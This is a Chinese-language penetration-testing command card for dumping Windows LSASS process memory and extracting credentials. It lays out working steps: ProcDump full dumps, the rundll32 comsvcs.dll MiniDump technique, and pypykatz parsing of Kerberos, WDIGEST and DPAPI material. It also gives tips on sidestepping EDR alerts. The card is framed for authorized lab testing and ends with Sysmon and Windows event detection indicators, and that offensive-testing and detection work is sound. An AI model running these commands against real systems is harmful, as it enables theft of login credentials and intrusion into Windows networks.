# LSASS 凭据转储（R-CRD-01）

- 服务：LSASS（本地安全机构子系统，`lsass.exe` 进程内存） ｜ 端口：— ｜ 动作：转储 `lsass.exe` 进程内存并离线解析登录会话与密钥材料 ｜ 工具：`procdump`、`rundll32`（comsvcs.dll `MiniDump`）、`handle`、`pypykatz`、PowerShell CIM ｜ 适用系统与版本：Windows 10/11（管理员高完整性会话）；Sysinternals ProcDump v12.x、handle 5.x；pypykatz 0.6.x ｜ 前提：目标授权；运行会话具有 `SeDebugPrivilege`（管理员高完整性令牌默认启用）；转储文件含真实凭据材料，只保存在受控实验室目录，测试后立即删除 ｜ 占位符：`<PID>`、`<DUMP_PATH>`、`<OUT>` ｜ 证据状态：靶场实测

## 确认目标与令牌前提

`Get-Process lsass | Select-Object Id, ProcessName; Get-CimInstance Win32_Process -Filter "Name='lsass.exe'" | ForEach-Object { Invoke-CimMethod -InputObject $_ -MethodName GetOwner }`
条件：转储前确认 `lsass.exe` 的 PID 与属主时使用；属主应为 `NT AUTHORITY\SYSTEM`。
作用：前段 `Get-Process` 取 PID 与进程名，记下作为 `<PID>`；后段按名称取进程对象并调用 CIM `GetOwner` 查属主，区分 SYSTEM 与普通用户进程。
`whoami /priv | Select-String -Pattern 'SeDebugPrivilege|SeImpersonatePrivilege'`
条件：确认当前令牌中调试、模拟特权是否已启用时使用。
作用：`/priv` 列出令牌特权，`Select-String` 只筛这两项；管理员高完整性会话下通常 `SeDebugPrivilege`、`SeImpersonatePrivilege` 为 `Enabled`，而 `SeTakeOwnershipPrivilege`、`SeLoadDriverPrivilege`、`SeBackupPrivilege`、`SeRestorePrivilege` 为 `Disabled`。

## ProcDump 完整转储

`procdump64.exe -accepteula -ma <PID> <DUMP_PATH>`
条件：当前会话有 `SeDebugPrivilege` 且 `<DUMP_PATH>` 可写时使用；只对授权主机执行。
作用：`-accepteula` 非交互接受 EULA，`-ma` 写 Full dump（含 Image/Mapped/Private 内存），成功输出 `Dump 1 complete: ... written in ... seconds`。`-mac` 为压缩 Full，`-mt` 为 Triage。
`Get-Item <DUMP_PATH> | Select-Object Length; Get-FileHash <DUMP_PATH> -Algorithm SHA256`
条件：转储后记录文件大小与哈希以便比对时使用。
作用：`Length` 为字节数，`-Algorithm SHA256` 给出摘要；同一进程两次转储的大小与哈希不同属正常（内存实时变化），不必据此怀疑失败。
`Format-Hex -Path <DUMP_PATH> -Count 8`
条件：确认输出文件是否为合法 minidump 时使用。
作用：读文件头字节；合法 minidump 以 `4D 44 4D 50`（`MDMP`）开头，否则文件可能不完整或被拦截。

## comsvcs.dll MiniDump 备用

`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> <DUMP_PATH> full`
条件：`procdump` 不可用或被拦截时的备选方式；同样需要 `SeDebugPrivilege`，在管理员高完整性会话执行。
作用：通过 `rundll32` 调用 `comsvcs.dll` 的 `MiniDump` 导出，参数依次为 PID、输出路径、`full`（完整内存）；输出大小受权限与调用方式影响，若只有几十到几百 KB 不能当作完整 LSASS 镜像。

## 离线解析（pypykatz）

`pypykatz lsa minidump <DUMP_PATH> > <OUT> 2>&1`
条件：在离线分析机（pypykatz 0.6.x）解析转储文件时使用；输出重定向到 `<OUT>`，避免终端刷屏。
作用：解析 minidump 中的登录会话与 LSA 机密；`2>&1` 把告警一并写入文件。`rc=0` 且有多个 `== LogonSession ==` 段表示解析正常。
`grep -n 'LogonSession\|Kerberos\|WDIGEST\|DPAPI' <OUT> | tail -20`
条件：输出较长、需定位会话段与末尾密钥段时使用。
作用：按关键词筛出 `== LogonSession ==`、`== Kerberos ==`、`== WDIGEST ==`、`== DPAPI ==` 等标题行；解析出的 `key_guid`、`masterkey` 与明文凭据不写入卡片与报告。

## 预期输出与失败分支

- 管理员高完整性会话下 `procdump` 的 `-ma` 转储成功，dump 文件头为 `MDMP`，pypykatz 可解析出多个登录会话段。非管理员执行报 `Access is denied` 属权限语义推断，本卡未单独实测，不应写成实测结果。
- `handle64 -p <PID> lsass` 的句柄查询返回 `No matching handles found.`：这是 handle 按名称过滤未命中，不代表 lsass 未被打开；不要据此判断「无法转储」。
- `procdump` 被 EDR 拦截或文件写不出：更换受控输出目录、检查杀软隔离区，不要连续重试触发告警。
- 离线解析得到空输出或报错：确认 `<DUMP_PATH>` 开头为 `MDMP`、文件未被截断；Triage 或 comsvcs 的小体积转储可能缺少所需内存段。
- 需要域凭据（含域缓存哈希）时，LSASS 之外还要看 [SAM与LSA.md](SAM与LSA.md) 的注册表导出；需要 DPAPI 主密钥的用户口令，见 [DPAPI与浏览器.md](DPAPI与浏览器.md)。

## 对应检测观测

- Sysmon Event ID 10（进程访问 `lsass.exe`，GrantedAccess 含 `0x1FFFFF`/`0x1010` 等）与 Windows 4688 创建 `procdump.exe`、`rundll32.exe` 带 `comsvcs.dll,MiniDump`。
- `SeDebugPrivilege` 启用（4672/4673）并伴随大体积 `.dmp` 文件写入；Sysmon 11 文件创建可捕获。
- 管理员会话中 `SeDebugPrivilege` 通常本来就 Enabled，仅看 `whoami /priv` 不能判断是否发生转储，应看进程访问事件与 4688。

## 相关

- 机制正文：[LSASS内存转储-T1003.001.md](../../LSASS内存转储-T1003.001.md)、[LSASS保护与凭据读取](../../LSASS保护与凭据读取/README.md)
- 同一批次：[SAM与LSA.md](SAM与LSA.md)、[Windows令牌.md](../提权命令卡/Windows令牌.md)
- 检测规则：[Sysmon日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Windows审计证据](../../../../检测响应/Windows审计证据/README.md)

## 来源与许可

- ProcDump v12.x、handle 5.x（Sysinternals，Microsoft 许可）、pypykatz 0.6.x（MIT，<https://github.com/skelsec/pypykatz>）；项目自行补写，MIT 许可。
- 卡片只保留命令、判读与边界，转储文件与解析输出不入库。
